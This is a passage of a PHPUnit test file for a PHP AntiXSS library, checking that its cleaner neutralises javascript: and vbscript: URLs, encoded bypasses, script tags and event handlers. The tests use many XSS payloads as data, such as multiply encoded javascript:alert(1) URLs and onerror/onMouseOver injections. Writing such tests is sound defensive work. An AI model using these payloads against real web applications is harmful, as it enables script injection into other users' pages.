                static::assertTrue($antiXss->isXssFound(), 'testing: ' . $url);

                // the result does not change anymore, but inside of a text "javascript: Tips & Tricks" is removed
                if (\strpos($text, 'Tips') === false) {
                    static::assertSame('- ' . $url, $antiXss->xss_clean('- ' . $url), 'testing: ' . $url);
                    static::assertFalse($antiXss->isXssFound(), 'testing: ' . $url);
                }
            }
        }

        // the decoded string is never returned
        foreach (['java&amp;NewLine;script&amp;colon; Foo', 'java%0Ascript%3A Foo', '+javascript%3A Foo', '+javascript%3A Tips & Tricks', 'javascript&amp;colon; &amp;lt;img src=x onerror=alert(1)&amp;gt;', 'javascript%253A %253Cscript%253Ealert(1)%253C/script%253E'] as $url) {
            $antiXss = new AntiXSS();
            $result = $antiXss->xss_clean($url);
            static::assertTrue($antiXss->isXssFound(), $url);
            static::assertFalse(self::isJavaScriptUrlAfterDecoding($result), $result);
            static::assertFalse(\strpos($result, '<script'), $result);
            static::assertFalse(\strpos($result, 'onerror'), $result);
        }

        // "javascript" is allowed
        $antiXss = (new AntiXSS())->removeNeverAllowedCallStrings(['javascript']);
        static::assertSame('JavaScript%3A Basics', $antiXss->xss_clean('JavaScript%3A Basics'));
        static::assertFalse($antiXss->isXssFound());
    }

    public function testReturnedStringIsNoJavaScriptUrlInCompressedHtml()
    {
        // simple functions that compress html, as they are used in many projects
        $functions = [
            'keep the last char'    => static function (string $html): string {
                return (string) \preg_replace(['/\>[^\S ]+/s', '/[^\S ]+\</s', '/(\s)+/s'], ['>', '<', '\\1'], $html);
            },
            'two or more'           => static function (string $html): string {
                return (string) \preg_replace('/\s{2,}/', '', $html);
            },
            'tabs, newlines, "  "'  => static function (string $html): string {
                return \str_replace(["\r\n", "\r", "\n", "\t", '  '], '', $html);
            },
            'trim every line'       => static function (string $html): string {
                return \implode('', \array_map('trim', \explode("\n", $html)));
            },
            'around ":"'            => static function (string $html): string {
                return (string) \preg_replace('/\s*([{};:,])\s*/', '$1', $html);
            },
            'everything'            => static function (string $html): string {
                return (string) \preg_replace('/[\x00-\x20]+/', '', $html);
            },
        ];

        $chars = [' ', "\t", "\n", "\r", "\f", "\v", "\x01"];
        $spaces = $chars;
        foreach ($chars as $first) {
            foreach ($chars as $second) {
                $spaces[] = $first . $second;
                $spaces[] = $first . $second . "\n";
            }
        }

        $found = [];
        foreach ($spaces as $space) {
            foreach (['javascript' . $space . ':', 'JavaScript' . \rawurlencode($space) . '%3A', 'java' . $space . 'script' . $space . ':', $space . 'javascript' . $space . ':'] as $scheme) {
                $url = $scheme . " foo: break foo ; document.body.setAttribute ('x', '1')";
                $antiXss = new AntiXSS();
                $result = $antiXss->xss_clean($url);
                static::assertTrue($antiXss->isXssFound(), 'testing: ' . $url);

                foreach ($functions as $name => $function) {
                    static::assertFalse(self::isJavaScriptUrl($function($result)), 'testing: ' . $name . ' | ' . $url . ' => ' . $result);
                    static::assertFalse(self::isJavaScriptUrl($function(\rawurldecode($result))), 'testing: ' . $name . ' | ' . $url . ' => ' . $result);

                    // the test is only useful, if the function creates a new URL
                    if (!self::isJavaScriptUrl(\rawurldecode($url)) && self::isJavaScriptUrl($function(\rawurldecode($url)))) {
                        $found[$name] = true;
                    }
                }
            }
        }
        static::assertSame(\array_keys($functions), \array_values(\array_intersect(\array_keys($functions), \array_keys($found))));
    }

    public function testReturnedStringIsNoJavaScriptUrlAfterDecodingOfRandomStrings()
    {
        \mt_srand(426);
        $found = 0;
        for ($i = 0; $i < 3000; ++$i) {
            $string = 'javascript:' . [' Foo', ' Tips & Tricks', ' Foo <b>x</b>', ''][\mt_rand(0, 3)];
            for ($layer = \mt_rand(1, 3); $layer > 0; --$layer) {
                $encoded = '';
                foreach (\str_split($string) as $char) {
                    $encoded .= [$char, $char, \rawurlencode($char), '%' . \bin2hex($char), '&#' . \ord($char) . ';', '&#x' . \bin2hex($char) . ';', \htmlspecialchars($char)][\mt_rand(0, 6)];
                }
                $string = $encoded;
            }

            $antiXss = new AntiXSS();
            $result = $antiXss->xss_clean($string);
            static::assertFalse(self::isJavaScriptUrlAfterDecoding($result), 'testing: ' . $string . ' => ' . $result);
            if (self::isJavaScriptUrlAfterDecoding($string)) {
                static::assertTrue($antiXss->isXssFound(), 'testing: ' . $string);
                ++$found;
            }
        }
        static::assertGreaterThan(2000, $found);
    }

    public function testReturnedStringIsNoJavaScriptUrlAfterStepsOfRandomStrings()
    {
        // "javascript:1", if the steps are used in the right order, but not with "html_entity_decode()"
        static::assertTrue(self::isJavaScriptUrlAfterSteps('javascript&amp;#58&#49;'));
        static::assertFalse(self::isJavaScriptUrl(\html_entity_decode('javascript&amp;#58&#49;', \ENT_QUOTES | \ENT_HTML5, 'UTF-8')));

        $found = 0;
        foreach (self::randomEncodedJavaScriptUrls(3000) as $string) {
            $antiXss = new AntiXSS();
            $result = $antiXss->xss_clean($string);
            static::assertFalse(self::isJavaScriptUrlAfterSteps($result), 'testing: ' . $string . ' => ' . $result);
            if (self::isJavaScriptUrlAfterSteps($string)) {
                static::assertTrue($antiXss->isXssFound(), 'testing: ' . $string);
                ++$found;
            }
        }
        static::assertGreaterThan(1000, $found);
    }

    public function testDecodingOfTheReturnedStringIsLimited()
    {
        // only the start of the string is checked, so the scheme can be behind the limit or on it
        foreach (['%20', '%2520', '&amp;#32;', '&amp;Tab;'] as $space) {
            foreach (['javascript%3A', 'java&amp;#115cript&amp;#58;', 'java%26%23115;cript%26%2358;'] as $scheme) {
                for ($i = 0; $i < 60; ++$i) {
                    foreach (['', '<b>x</b>'] as $html) {
                        $url = \str_repeat($space, \intdiv(256 - $i, \strlen($space))) . $scheme . ' Foo' . $html;
                        $antiXss = new AntiXSS();
                        static::assertSame('- ' . $url, $antiXss->xss_clean($url));
                        static::assertTrue($antiXss->isXssFound());
                    }
                }
            }
        }
        foreach (['%' . \str_repeat('25', 3000) . '3A', '&' . \str_repeat('amp;', 3000) . 'colon;', '&amp;#' . \str_repeat('0', 3000) . '58;', \str_repeat('%', 3000) . \str_repeat('3', 2999) . 'A'] as $colon) {
            foreach (['', '<b>x</b>'] as $html) {
                $antiXss = new AntiXSS();
                static::assertSame('- javascript' . $colon . ' Foo' . $html, $antiXss->xss_clean('javascript' . $colon . ' Foo' . $html));
                static::assertTrue($antiXss->isXssFound());
            }
        }

        // too many meanings: also reported, if there is no "javascript:"
        foreach (['&#53', '&%2348', '&#50&#53', '%&#50&#53'] as $part) {
            $antiXss = new AntiXSS();
            static::assertSame('- ' . \str_repeat($part, 60), $antiXss->xss_clean(\str_repeat($part, 60)));
            static::assertTrue($antiXss->isXssFound());
        }

        // the html-tag turns off the decoding of the text in the other steps, so this is the runtime of the last check
        foreach (['%25', '25', 'amp;', '#38;', '%', '%2', '&#97;mp;', '&#0', '%20', '%0'] as $part) {
            foreach (['javascript%', 'javascript&', ''] as $start) {
                $time = \microtime(true);
                (new AntiXSS())->xss_clean($start . \str_repeat($part, 20000) . '3A Foo<b>x</b>');
                static::assertLessThan(5.0, \microtime(true) - $time, 'testing: ' . $start . $part);
            }
        }
    }

    public function testReturnedStringIsNeverAJavaScriptUrlWithACustomReplacement()
    {
        $urls = self::javaScriptUrls();
        // the replacement and the text behind it are a new URL
        $urls[] = 'javascript:script: Username';
        $urls[] = 'javascript:: Username';
        $urls[] = 'javascript:alert(1)javascript: Username';
        $urls[] = 'javascript:alert(1)javascript&amp;colon; Username';

        foreach (['[removed]', 'java', 'javascript', 'javascript:', ' JavaScript&colon;', '&#106;avascript: Foo', '$1', '\\1', '${1}', "\t"] as $replacement) {
            $antiXss = (new AntiXSS())->setReplacement($replacement);
            foreach ($urls as $url) {
                $result = $antiXss->xss_clean($url);
                static::assertFalse(self::isJavaScriptUrl($result), 'testing: ' . $replacement . ' | ' . $url . ' => ' . $result);
                static::assertTrue($antiXss->isXssFound(), 'testing: ' . $replacement . ' | ' . $url);
                static::assertFalse(self::isJavaScriptUrl($antiXss->xss_clean($result)), 'testing: ' . $replacement . ' | ' . $url);
            }

            static::assertSame('JavaScript - The Good Parts', $antiXss->xss_clean('JavaScript: The Good Parts'));
        }
    }

    public function testReturnedStringIsNoJavaScriptUrlAfterDecodingWithACustomReplacement()
    {
        $urls = [
            'javascript:alert(1)',
            'javascript:alert(1);%3A Foo',
            'javascript:alert(1);&amp;colon; Foo',
            'javascript:alert(1)//3A Foo',
            'javascript:alert(1)(58; Foo',
            'javascript:javascript%253A Foo',
            'javascript&colon;alert(1)javascript&amp;#58; Foo',
            'java%2573cript%253A Foo',
            'javascript&amp;#58&#49;; Foo',
            'java%2500script%26colon%3B Foo',
            '<script>alert(1)</script>javascript%3A Foo',
            '<script>alert(1)</script>:Foo',
            '<script>alert(1)</script>%3AFoo',
            '<script>alert(1)</script>script&amp;colon;Foo',
        ];

        // a part of the URL is in the replacement, and it is also encoded
        foreach (['', '%', '&', '&amp;', '&#', '%25', "\x00", '+', 'java', 'java%73', 'javascript', 'javascript%', 'javascript%253', 'javascript&#', 'javascript&amp;', 'javascript%3A', 'javascript%253A', 'javascript&amp;colon;', 'java%2573cript%26%2358;', '%0', 'javascript&#5'] as $replacement) {
            $antiXss = (new AntiXSS())->setReplacement($replacement);
            foreach ($urls as $url) {
                $result = $antiXss->xss_clean($url);
                static::assertFalse(self::isJavaScriptUrlAfterSteps($result), 'testing: ' . $replacement . ' | ' . $url . ' => ' . $result);
                static::assertFalse(self::isJavaScriptUrlAfterDecoding($result), 'testing: ' . $replacement . ' | ' . $url . ' => ' . $result);
                static::assertTrue($antiXss->isXssFound(), 'testing: ' . $replacement . ' | ' . $url);

                $result = $antiXss->xss_clean($result);
                static::assertFalse(self::isJavaScriptUrlAfterSteps($result), 'testing again: ' . $replacement . ' | ' . $url . ' => ' . $result);
            }
        }
    }

    public function testReturnedStringIsCheckedAlsoIfTheColonWasReplaced()
    {
        // the ":" is replaced, and the start of the string has too many encoded chars, so it is also reported by the last check
        $spaces = \str_repeat('&#1;', 100);
        $antiXss = new AntiXSS();
        static::assertSame('- ' . $spaces . 'javascript - Foo', $antiXss->xss_clean($spaces . 'javascript: Foo'));
        static::assertTrue($antiXss->isXssFound());

        // only the ":" is replaced
        $spaces = \str_repeat('&#1;', 10);
        static::assertSame($spaces . 'javascript - Foo', $antiXss->xss_clean($spaces . 'javascript: Foo'));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testBigArrayWithCraftedUrlsIsFastAndNeedsLittleMemory()
    {
        $crafted = [];
        foreach (['&#0', '&#9%39', '&#1&#48', '%2%35', '&#x&#x', '&amp', '%%32%35', "%0\x00"] as $part) {
            for ($i = 0; $i < 125; ++$i) {
                $crafted[] = \substr(\str_repeat($part, 100), 0, 250) . \sprintf('%06d', $i);
            }
        }

        // INFO: without "memory_reset_peak_usage()" (PHP < 8.2), the peak can be from an earlier test, so it's only
        //       measured with PHP >= 8.2
        $measurePeak = \function_exists('memory_reset_peak_usage');
        if ($measurePeak) {
            \memory_reset_peak_usage();
        }
        $before = \memory_get_usage();
        $start = \microtime(true);
        $antiXss = new AntiXSS();
        $result = $antiXss->xss_clean($crafted);
        $duration = \microtime(true) - $start;
        $peak = \memory_get_peak_usage() - $before;

        static::assertCount(1000, $result);
        static::assertTrue($antiXss->isXssFound());
        static::assertLessThan(10.0, $duration);
        if ($measurePeak) {
            static::assertLessThan(16 * 1024 * 1024, $peak);
        }
    }

    /**
     * The other never allowed URL schemes (e.g. "vbscript:") are handled like "javascript:": only words behind the scheme
     * were kept and not reported, but words are also code, e.g. "vbscript: msgbox 1" or "jscript: name" in old browsers.
     */
    public function testReturnedStringIsNeverAUrlWithAnotherNeverAllowedScheme()
    {
        $schemes = \Closure::bind(static function (): array {
            return (new AntiXSS())->_never_allowed_call_strings;
        }, null, AntiXSS::class)();
        static::assertContains('vbscript', $schemes);
        static::assertContains('view-source', $schemes);
        static::assertGreaterThan(10, \count($schemes));

        $compress = static function (string $html): string {
            return (string) \preg_replace('/[\x00-\x20]+/', '', $html);
        };
        // the browser decodes a number also without the ";" and for control chars
        $decode = static function (string $html): string {
            return \html_entity_decode((string) \preg_replace_callback('/&#(x[[:xdigit:]]++|\d++);?+/i', static function (array $match): string {
                return \chr(\intval(\ltrim($match[1], 'xX'), \stripos($match[1], 'x') === 0 ? 16 : 10));
            }, $html), \ENT_QUOTES | \ENT_HTML5, 'UTF-8');
        };

        // INFO: "javascript:" has its own tests, and the filters remove more of its text (e.g. "javascript: name")
        foreach (\array_diff($schemes, ['javascript']) as $scheme) {
            foreach (['msgbox 1', 'execute name', 'name', 'Username', 'The Good Parts', 'throw 1', ''] as $text) {
                // plain or encoded once: the ":" is replaced and the text is kept
                foreach ([
                    $scheme . ':',
                    ' ' . \ucfirst($scheme) . ':',
                    "\x01" . \substr($scheme, 0, 2) . "\n" . \substr($scheme, 2) . ':',
                    '&#1;&#x20;' . $scheme . '&colon;',
                    '&#' . \ord($scheme[0]) . ';' . \substr($scheme, 1) . '&#x3a;',
                    $scheme . ' :',
                    $scheme . "\t\n&#32;&#58",
                ] as $start) {
                    $url = $start . ' ' . $text;
                    static::assertTrue(self::isJavaScriptUrl($compress($decode($url)), $scheme), 'testing: ' . $url);

                    $antiXss = new AntiXSS();
                    $result = $antiXss->xss_clean($url);
                    static::assertTrue($antiXss->isXssFound(), 'testing: ' . $url);
                    static::assertFalse(self::isJavaScriptUrlAfterDecoding($result, $scheme), 'testing: ' . $url . ' => ' . $result);
                    static::assertFalse(self::isJavaScriptUrlAfterDecoding($compress($result), $scheme), 'testing: ' . $url . ' => ' . $result);
                    static::assertSame(' - ' . $text, \substr($result, -\strlen(' - ' . $text)), 'testing: ' . $url);

                    // the result does not change anymore
                    static::assertSame($result, $antiXss->xss_clean($result), 'testing: ' . $url);
                    static::assertFalse($antiXss->isXssFound(), 'testing: ' . $url);
                }

                // encoded more than once, or with URL encoding: the decoded string is never returned
                foreach ([
                    $scheme . '%3A',
                    $scheme . '%253a',
                    $scheme . '&amp;colon;',
                    $scheme . '%26%2358',
                    $scheme . '%u003A',
                    '%' . \dechex(\ord($scheme[0])) . \substr($scheme, 1) . '&amp;#58;',
                    \substr($scheme, 0, 1) . '%00' . \substr($scheme, 1) . '+%3A',
                    '%2520' . $scheme . '%2520%253A',
                ] as $start) {
                    $url = $start . ' ' . $text;

                    $antiXss = new AntiXSS();
                    $result = $antiXss->xss_clean($url);
                    static::assertSame('- ' . $url, $result, 'testing: ' . $url);
                    static::assertTrue($antiXss->isXssFound(), 'testing: ' . $url);

                    static::assertSame($result, $antiXss->xss_clean($result), 'testing: ' . $url);
                    static::assertFalse($antiXss->isXssFound(), 'testing: ' . $url);
                }
            }

            // no URL scheme: the string is not changed
            foreach ([$scheme, $scheme . ' is a word: text', $scheme . 's: text', 'a' . $scheme . ': text', $scheme . '%3B text', 'Book: ' . $scheme . ': text', '<p>' . $scheme . ': text</p>'] as $harmless) {
                $antiXss = new AntiXSS();
                static::assertSame($harmless, $antiXss->xss_clean($harmless));
                static::assertFalse($antiXss->isXssFound(), $harmless);
            }
        }

        // the replacement and the text behind it are a new URL
        foreach (['vbscript', 'vbscript:', ' VBScript&colon;', 'jscript%3A'] as $replacement) {
            $antiXss = (new AntiXSS())->setReplacement($replacement);
            foreach (['javascript:alert(1): name', 'vbscript:msgbox(1): name', 'vbscript:x(1)vbscript: name', 'javascript:: name'] as $url) {
                $result = $antiXss->xss_clean($url);
                static::assertTrue($antiXss->isXssFound(), 'testing: ' . $replacement . ' | ' . $url);
                foreach (['javascript', 'vbscript', 'jscript'] as $scheme) {
                    static::assertFalse(self::isJavaScriptUrlAfterDecoding($result, $scheme), 'testing: ' . $replacement . ' | ' . $url . ' => ' . $result);
                }
            }
        }

        // a new scheme, also with a "+" (it is a space after "urldecode()")
        $antiXss = (new AntiXSS())->addNeverAllowedCallStrings(['web+foo']);
        static::assertSame('web+foo - Foo Bar', $antiXss->xss_clean('web+foo: Foo Bar'));
        static::assertTrue($antiXss->isXssFound());
        static::assertSame('- web%2Bfoo%3A Foo Bar', $antiXss->xss_clean('web%2Bfoo%3A Foo Bar'));
        static::assertTrue($antiXss->isXssFound());
        static::assertSame('web+bar: Foo Bar', $antiXss->xss_clean('web+bar: Foo Bar'));
        static::assertFalse($antiXss->isXssFound());

        // a scheme that is allowed
        $antiXss = (new AntiXSS())->removeNeverAllowedCallStrings(['mocha']);
        static::assertSame('Mocha: tests', $antiXss->xss_clean('Mocha: tests'));
        static::assertSame('Mocha%3A tests', $antiXss->xss_clean('Mocha%3A tests'));
        static::assertFalse($antiXss->isXssFound());
        static::assertSame('VBScript - Basics', $antiXss->xss_clean('VBScript: Basics'));
        static::assertTrue($antiXss->isXssFound());

        // the schemes are cached, and a change of them is used by the same instance
        $antiXss->addNeverAllowedCallStrings(['mocha']);
        static::assertSame('Mocha - tests', $antiXss->xss_clean('Mocha: tests'));
        static::assertSame('- Mocha%3A tests', $antiXss->xss_clean('Mocha%3A tests'));
        $antiXss->removeNeverAllowedCallStrings(['mocha', 'vbscript']);
        static::assertSame('Mocha: tests', $antiXss->xss_clean('Mocha: tests'));
        static::assertSame('VBScript%3A Basics', $antiXss->xss_clean('VBScript%3A Basics'));
        static::assertFalse($antiXss->isXssFound());

        // many new schemes (one regex for all of them is too large for PCRE)
        $newSchemes = [];
        for ($i = 0; $i < 200; ++$i) {
            $newSchemes[] = 'my-long-scheme-' . $i . 'x';
        }
        $antiXss = (new AntiXSS())->addNeverAllowedCallStrings($newSchemes);
        foreach (['Hello world', '<p>What is new?</p>', 'my-long-scheme-1: x'] as $harmless) {
            static::assertSame($harmless, $antiXss->xss_clean($harmless));
            static::assertFalse($antiXss->isXssFound(), $harmless);
        }
        foreach (['my-long-scheme-0x', 'my-long-scheme-199x', 'javascript', 'vbscript'] as $scheme) {
            static::assertSame($scheme . ' - Foo Bar', $antiXss->xss_clean($scheme . ': Foo Bar'));
            static::assertTrue($antiXss->isXssFound(), $scheme);
        }
    }

    public function testJavaScriptUrlInAnArrayIsFound()
    {
        $antiXss = new AntiXSS();

        foreach ([
            ['JavaScript: Basics', 'foo', 'bar'],
            ['foo', 'JavaScript: Basics', 'bar'],
            ['foo', 'bar', 'JavaScript: Basics'],
            ['a' => 'foo', 'b' => ['c' => ['JavaScript: Basics']], 'd' => 'bar'],
        ] as $input) {
            $expected = $input;
            \array_walk_recursive($expected, static function (&$value) {
                $value = \str_replace('JavaScript:', 'JavaScript -', $value);
            });

            static::assertSame($expected, $antiXss->xss_clean($input));
            static::assertTrue($antiXss->isXssFound());

            static::assertSame($expected, $antiXss->xss_clean($expected));
            static::assertFalse($antiXss->isXssFound());
        }
    }

    /**
     * Only text that can not be the start of an attribute value is kept.
     */
    public function testUrlWithCodeIsRemovedFromAttributes()
    {
        $testArray = [
            '<form-x action="javascript: foo">x</form-x>'           => '<form-x action="">x</form-x>',
            '<p data-url="javascript: Foo bar">x</p>'               => '<p data-url="">x</p>',
            '<p data-url= \'javascript: foo\'>x</p>'                => '<p data-url= \'\'>x</p>',
            '<p title=">" data-url="javascript: foo">x</p>'         => '<p title=">" data-url="">x</p>',
            '<p title="> JavaScript: x" data-url="javascript: foo">x</p>' => '<p title="> JavaScript: x" data-url="">x</p>',
            '<p title="JavaScript: Basics" data-url="javascript: foo">x</p>' => '<p title="JavaScript: Basics" data-url="">x</p>',
            '<p :title="javascript: foo">x</p>'                     => '<p :title="">x</p>',
            // a list of URLs
            '<p values=">x;javascript: foo">x</p>'                  => '<p values=">x;">x</p>',
            // not only words
            '<p>javascript:foo`1`</p>'                              => '<p>/p>',
        ];

        foreach ($testArray as $before => $after) {
            $antiXss = new AntiXSS();
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $before);
        }

        // the value ends at the "'"
        $antiXss = new AntiXSS();
        static::assertSame("'s bar", $antiXss->xss_clean("javascript: foo's bar"));
        static::assertTrue($antiXss->isXssFound());

        // linear runtime
        foreach (['>JavaScript: a', '> a ', 'JavaScript: ', "JavaScript: Foo'", 'a (', '<p title="JavaScript: a', ' title="', '; '] as $part) {
            $start = \microtime(true);
            (new AntiXSS())->xss_clean(\str_repeat($part, 5000) . ' javascript: foo');
            static::assertLessThan(5.0, \microtime(true) - $start, 'testing: ' . $part);
        }

        // the text ends with something that is not kept
        foreach (['<p>', 'x ', '<p title="x '] as $prefix) {
            foreach (['(', '`'] as $suffix) {
                $start = \microtime(true);
                (new AntiXSS())->xss_clean($prefix . \str_repeat('JavaScript: ', 40000) . $suffix . ($prefix === 'x ' ? '' : '">'));
                static::assertLessThan(5.0, \microtime(true) - $start, 'testing: ' . $prefix . $suffix);
            }
        }
    }

    /**
     * The end tags of the page do not close these tags, so without an end tag they hide everything behind the output.
     */
    public function testOpenTextOnlyTagsAreEncoded()
    {
        $testArray = [
            '<xmp>spam'                                       => '&lt;xmp>spam',
            'a <XMP class="x">b<b>c</b>'                      => 'a &lt;XMP class="x">b<b>c</b>',
            '<xmp>a</xmp><xmp>b'                              => '<xmp>a</xmp>&lt;xmp>b',
            '<noembed>spam</xmp>'                             => '&lt;noembed>spam</xmp>',
            '<noframes>a</noframes_x>'                        => '&lt;noframes>a</noframes_x>',
            '<template>spam'                                  => '&lt;template>spam',
            '<template/>spam'                                 => '&lt;template/>spam',
            '</template><template>spam'                       => '</template>&lt;template>spam',
            '<template>a</template><p>b</p><template>c'       => '<template>a</template><p>b</p>&lt;template>c',
            '<template>a<template>b</template>'               => '&lt;template>a&lt;template>b</template>',
            // no end tag of the template
            '<template><p title="</template>">spam</p>'       => '&lt;template><p title="&lt;/template>">spam</p>',
            '<template><xmp></template></xmp>'                => '&lt;template>&lt;xmp></template></xmp>',
            '<xmp title="</xmp>">spam'                        => '&lt;xmp title="&lt;/xmp>">spam',
            '<noframes title="</noframes> ">a<noembed>b'      => '&lt;noframes title="&lt;/noframes> ">a&lt;noembed>b',
            '<template></template-x>'                         => '&lt;template></template-x>',
            // a tag in the value would be a tag, if only the first one is encoded
            '<template title="<template>">spam'               => '&lt;template title="&lt;template>">spam',
        ];

        foreach ($testArray as $before => $after) {
            $antiXss = new AntiXSS();
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $before);
            static::assertSame($after, $antiXss->xss_clean($after), 'testing: ' . $after);
        }

        // closed, also behind html that is changed and with an end tag in an attribute value
        static::assertSame(
            '<b >a</b><p lang=a"b>b</p><template title="&lt;/template>">c</template>',
            (new AntiXSS())->xss_clean('<b onfoo="x">a</b><p lang=a"b>b</p><template title="</template>">c</template>')
        );

        // these tags can be allowed
        $antiXss = (new AntiXSS())->addDoNotCloseHtmlTags(['xmp', 'template']);
        static::assertSame('<template><xmp>spam', $antiXss->xss_clean('<template><xmp>spam'));
        static::assertFalse($antiXss->isXssFound());

        // the other tags behind them are still checked
        $antiXss = (new AntiXSS())->addDoNotCloseHtmlTags(['template']);
        static::assertSame('<template><xmp>a</xmp>', $antiXss->xss_clean('<template><xmp>a</xmp>'));
        static::assertFalse($antiXss->isXssFound());
        static::assertSame('<template><xmp>a</xmp>&lt;xmp>b', $antiXss->xss_clean('<template><xmp>a</xmp><xmp>b'));
        static::assertTrue($antiXss->isXssFound());

        // everything behind an open "<xmp>" is text
        $antiXss = (new AntiXSS())->addDoNotCloseHtmlTags(['xmp']);
        static::assertSame('<xmp><template>a</template>', $antiXss->xss_clean('<xmp><template>a</template>'));
        static::assertFalse($antiXss->isXssFound());
        static::assertSame('&lt;noembed><xmp>a', $antiXss->xss_clean('<noembed><xmp>a'));
        static::assertTrue($antiXss->isXssFound());

        // all of them
        $antiXss = (new AntiXSS())->addDoNotCloseHtmlTags(['xmp', 'noembed', 'noframes', 'template']);
        static::assertSame('<xmp>1 < 2 </b>', $antiXss->xss_clean('<xmp>1 < 2 </b>'));
        static::assertFalse($antiXss->isXssFound());

        // linear runtime
        foreach (['<template>', '<template></template>', '<xmp>', '<xmp></xmp>', '</template <template ', '<xmp><template></xmp>'] as $part) {
            $start = \microtime(true);
            (new AntiXSS())->xss_clean(\str_repeat($part, 5000));
            static::assertLessThan(5.0, \microtime(true) - $start, 'testing: ' . $part);
        }
    }

    public function testNewBrowserElementsAreEncoded()
    {
        foreach (['usermedia', 'install', 'fencedframe'] as $tag) {
            $html = '<' . $tag . ' class="x">spam</' . $tag . '>';

            $antiXss = new AntiXSS();
            static::assertSame('&lt;' . $tag . ' class="x"&gt;spam&lt;/' . $tag . '&gt;', $antiXss->xss_clean($html));
            static::assertTrue($antiXss->isXssFound());

            $antiXss = (new AntiXSS())->removeEvilHtmlTags([$tag]);
            static::assertSame($html, $antiXss->xss_clean($html));
            static::assertFalse($antiXss->isXssFound());
        }
    }

    public function testStripe4byteCharsRuntime()
    {
        $antiXss = (new AntiXSS())->setStripe4byteChars(true);

        foreach ([
            [\str_repeat("a\u{1F600}", 20000), \str_repeat('a', 20000)],
            // nested parts of 4-byte chars
            [\str_repeat("\xF0", 20000) . \str_repeat("\x98", 60000), ''],
            // only first bytes
            [\str_repeat("\xF1a", 20000), \str_repeat("\xF1a", 20000)],
        ] as list($before, $after)) {
            $start = \microtime(true);
            $output = $antiXss->xss_clean($before);
            $duration = \microtime(true) - $start;

            static::assertTrue($after === $output);
            static::assertFalse($antiXss->isXssFound());
            static::assertLessThan(5.0, $duration);
        }
    }

    public function testXssCleanStringArray()
    {
        // init
        $antiXss = new AntiXSS();

        $harmStrings = [
            '<input name="product" value="GOM-KC-350+550">'                                                                       => '&lt;input name="product" value="GOM-KC-350+550"&gt;',
            '<style type="text/css">html{font-family:sans-serif;-ms-text-size-adjust:100%;-webkit-text-size-adjust:100%}</style>' => '&lt;style type="text/css"&gt;html{font-family:sans-serif;-ms-text-size-adjust:100%;-webkit-text-size-adjust:100%}&lt;/style&gt;',
            '<meta name="viewport" content="width=device-width, initial-scale=1.0, minimal-ui">'                                  => '&lt;meta name="viewport" content="width=device-width, initial-scale=1.0, minimal-ui"&gt;',
            '<meta property="og:description" content="Lars Moelleken: Webentwickler & Sysadmin aus Krefeld" />'                   => '&lt;meta property="og:description" content="Lars Moelleken: Webentwickler & Sysadmin aus Krefeld" /&gt;',
            '&lt;meta name="viewport" content="width=device-width, initial-scale=1.0, minimal-ui"&gt;'                            => '&lt;meta name="viewport" content="width=device-width, initial-scale=1.0, minimal-ui"&gt;',
            '<link href="//fonts.googleapis.com/css?family=Open+Sans" rel="stylesheet" type="text/css"/>'                         => '&lt;link href="//fonts.googleapis.com/css?family=Open+Sans" rel="stylesheet" type="text/css"/&gt;',
            '<script src="//ajax.googleapis.com/ajax/libs/jquery/2.1.3/jquery.min.js"></script>'                                  => '[removed][removed]',
            '<!--[if lt IE 9]><script src="http://moelleken.org/vendor/bower/nwmatcher/src/nwmatcher.js"></script><![endif]-->'   => '&lt;!--[if lt IE 9]>[removed][removed]&lt;![endif]--&gt;',
            "Hello, i try to <script>alert('Hack');</script> your site"                                                           => 'Hello, i try to [removed] your site',
            'Simple clean string'                                                                                                 => 'Simple clean string',
            "Hello, i try to <script>alert('Hack')</script> your site"                                                            => 'Hello, i try to [removed] your site',
            '<a href="http://test.com?param1="+onMouseOver%3D"alert%281%29%3B&step=2&param12=A">test</a>'                         => '<a href="http://test.com?param1=">test</a>',
            '<a href="http://test.com?param1="+on💩MouseOver💩%3D"alert%281%29%3B&step=2&param12=A">test💩</a>'                      => '<a href="http://test.com?param1=">test💩</a>',
            '<a href="http://test.com?param1=lall&colon=foo;">test</a>'                                                           => '<a href="http://test.com?param1=lall&colon=foo;">test</a>',
            '<a href="http://test.com?param1=lall&colon;=foo;">test</a>'                                                          => '<a href="http://test.com?param1=lall&colon;=foo;">test</a>',
        ];

        $antiXss->setReplacement('[removed]');

        foreach ($harmStrings as $before => $after) {
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
        }

        // reset
        $antiXss->setReplacement('');
    }

    public function testXssCleanImageValid()
    {
        $harm_string = '<img src="test.png">';

        $xss_clean_return = (new AntiXSS())->xss_clean($harm_string);

        static::assertTrue($xss_clean_return === $harm_string);
    }

    public function testXssCleanImageInvalid()
    {
        $harm_string = '<img src=javascript:alert(String.fromCharCode(88,83,83))>';

        $xss_clean_return = (new AntiXSS())->xss_clean($harm_string);

        static::assertFalse($xss_clean_return === $harm_string);
    }

    public function testXssWithoutStartHtml()
    {
        $testArray = [
            'ads="onClick();" foo="555-666-0606" bar([!+!]) ody="" ></a>' => 'ads="();" foo="555-666-0606" bar([!+!]) ody="" ></a>',
        ];

        $antiXss = new AntiXSS();
        foreach ($testArray as $test => $expected) {
            static::assertSame($expected, $antiXss->xss_clean($test));
        }
    }

    public function testXssHash()
    {
        $antiXss = new AntiXSS();
        static::assertNull($antiXss->isXssFound());

        // init the "_xss_hash"-property
        $result = $antiXss->xss_clean('<void class="bar">foo</ onclick  = "foobar();" void>');
        static::assertSame('<void class="bar">foo</  void>', $result);
        static::assertTrue($antiXss->isXssFound());

        // ---

        $result = $antiXss->xss_clean('<void class="bar">foo</void>');
        static::assertSame('<void class="bar">foo</void>', $result);
        static::assertFalse($antiXss->isXssFound());
    }

    public function testMalformedOpeningTagIsEscapedOnce()
    {
        $antiXss = new AntiXSS();

        static::assertSame('&lt;div x', $antiXss->xss_clean('<div x'));
        static::assertTrue($antiXss->isXssFound());
    }

    /**
     * A "<" as the last char of the result opens a tag, if the page prints something that starts with a tag
     * name directly behind it, e.g. a second cleaned string: both are harmless alone, so it was kept and
     * "Anna <" . "script src=//example.com/x.js>" did form a script tag.
     */
    public function testLessThanAtTheEndIsEncoded()
    {
        $antiXss = new AntiXSS();

        $firstName = $antiXss->xss_clean('Anna <');
        static::assertSame('Anna &lt;', $firstName);
